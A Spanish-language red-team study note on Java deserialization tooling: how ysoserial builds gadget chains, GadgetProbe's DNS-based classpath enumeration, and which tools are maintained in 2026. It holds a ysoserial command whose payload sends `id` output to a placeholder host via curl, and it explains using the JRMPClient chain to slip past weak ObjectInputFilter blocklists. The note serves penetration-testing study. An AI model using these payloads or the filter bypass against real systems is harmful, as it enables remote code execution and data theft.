---
tags:
  - Web/Red-Team
  - Deserializacion
  - Pentesting/Explotacion
Descripción: "Cómo elige y construye cadenas ysoserial, cómo GadgetProbe enumera el classpath por DNS y el estado de mantenimiento del ecosistema en 2026"
Fecha de actualización: 2026-12-03
Nota previa: "[[06 - Formatos no nativos - Jackson, Fastjson, XStream y SnakeYAML]]"
Nota siguiente: "[[08 - Defensa en Java - ObjectInputFilter, JEP 290 y sus límites]]"
Area: "[[Deserialización avanzada.base|Deserialización avanzada]]"
---

`ysoserial` es la navaja del tema, pero usarla bien no es `java -jar ysoserial.jar CommonsCollections6 id` a ciegas: es saber **qué cadena** pedir, y eso exige enumerar primero qué hay en el `classpath`. Esta nota cierra el flujo Java —confirmar alcance ([[02 - URLDNS - la sonda ciega de deserialización Java|URLDNS]]) → enumerar → elegir cadena— y deja claro qué del ecosistema sigue vivo en 2026. El catálogo de herramientas completo vive en [[14 - Arsenal de herramientas de deserialización|el arsenal de deserialización]]; aquí interesa el *cómo* por dentro.

# ysoserial por dentro

`ysoserial` es una colección de generadores: cada cadena pública es una clase en el paquete `payloads` que implementa `ObjectPayload<T>` y construye el **grafo de objetos** serializado para esa cadena. La invocación básica:

```shell-session
$ java -jar ysoserial.jar CommonsCollections6 'curl http://x/`id`' > payload.bin
$ java -jar ysoserial.jar --help        # lista las cadenas y su dependencia
```

Lo que casi nadie usa y es lo potente es el paquete `exploit`, para sinks que no son un simple blob:

- `ysoserial.exploit.JRMPListener` — levanta un servidor **RMI (JRMP)** malicioso. Útil contra sinks RMI y como segundo salto.
- `ysoserial.exploit.JRMPClient` — la cadena `JRMPClient` hace que la víctima conecte a tu `JRMPListener`, que responde con el `payload` real. Sirve para **evadir filtros** que bloquean las clases de gadget: el objeto serializado inicial solo contiene clases del JRE (`Registry`, `RemoteObject`), y el gadget peligroso llega después por el canal RMI.
- `ysoserial.exploit.JNDI` — orquesta el servidor JNDI/LDAP de [[05 - JNDI injection y la familia Log4Shell]].

<mark style="background: #FFB86CA6;">La cadena `JRMPClient` es el truco para los `ObjectInputFilter` mal hechos</mark>: si el filtro solo bloquea `org.apache.commons.*` pero permite las clases RMI del JRE, el objeto inicial pasa el filtro y el gadget real entra por la segunda conexión.

# GadgetProbe: enumerar el classpath por DNS

El problema: para elegir cadena hay que saber qué librerías (y versiones) hay, y eso es ciego. **GadgetProbe** lo resuelve enviando objetos serializados que **referencian el nombre de una clase** concreta del `classpath` a sondear. La diferencia de comportamiento al deserializar —según exista o no esa clase— se observa por un canal lateral (típicamente DNS, al estilo URLDNS):

- Si la clase **existe**, la deserialización progresa de una forma.
- Si **no existe**, lanza `ClassNotFoundException` y el flujo difiere.

Alimentándolo con una *wordlist* de nombres de clase de librerías conocidas (Commons-Collections 3.1 vs 3.2.2, Spring, `commons-beanutils`, Groovy…), se reconstruye el `classpath` y <mark style="background: #ADCCFFA6;">se sabe exactamente qué cadena de ysoserial tiene posibilidades antes de dispararla</mark>.

# El estado real del ecosistema (2026)

Aquí es donde las guías mienten por omisión: varias de estas herramientas están abandonadas, y confiar en ellas sin verificar quema tiempo en un engagement.

| Herramienta | Estado 2026 | Implicación |
| --- | --- | --- |
| **`ysoserial`** (frohoff) | Vivo pero **casi congelado** (~1-2 commits/año desde 2021) | Los payloads funcionan; no esperes cadenas nuevas. Para las recientes, **compilar desde `master`** o usar forks |
| **Forks (`su18/ysoserial`)** | Añaden cadenas no mergeadas upstream | La vía para gadgets modernos (Spring nuevos, etc.) |
| **GadgetProbe** | **Abandonada (2021)** | Funciona, pero sin mantenimiento; su wordlist envejece |
| **Java-Deserialization-Scanner** (federicodotta, Burp) | **Vivo y mantenido** | La alternativa integrada: detección + ysoserial embebido + probing, dentro de Burp |
| **GadgetInspector** | Descubrimiento estático de cadenas · **stale** | Aún útil para encontrar cadenas en un `classpath` concreto |

> [!info]+ 2026 — el descubrimiento de cadenas se automatiza
> El cuello de botella histórico (encontrar cadenas nuevas a mano) se está rompiendo con IA y análisis neuro-simbólico. En marzo de 2026, Atredis confirmó 17 cadenas en dos días con un agente de IA (6 posiblemente nuevas); existe además el paper *GadgetHunter* (FSE 2026) sobre detección neuro-simbólica. Consecuencia para el defensor: las blacklists envejecen más rápido que nunca; para el atacante: un `classpath` "limpio" según ysoserial puede tener cadenas aún no publicadas. Fuente: [Waratek 2026](https://waratek.com/blogs/ai-java-deserialization-gadget-chains/).

> [!warning]+ Antes del engagement
> Comprobar el último commit/release de cada herramienta contra la API de GitHub (regla del vault). Plan por defecto: `ysoserial` desde `master` + `Java-Deserialization-Scanner` en Burp para el probing; GadgetProbe solo si su wordlist aún te sirve.

La tabla de decisión que convierte el inventario del `classpath` en una cadena concreta está en [[18 - Playbook de deserialización avanzada]].

> [!info]+ Fuentes
> Arquitectura y paquete `exploit`: [frohoff/ysoserial](https://github.com/frohoff/ysoserial). GadgetProbe: [BishopFox/GadgetProbe](https://github.com/BishopFox/GadgetProbe). Scanner de Burp: [federicodotta/Java-Deserialization-Scanner](https://github.com/federicodotta/Java-Deserialization-Scanner). Automatización 2026: [Waratek](https://waratek.com/blogs/ai-java-deserialization-gadget-chains/).
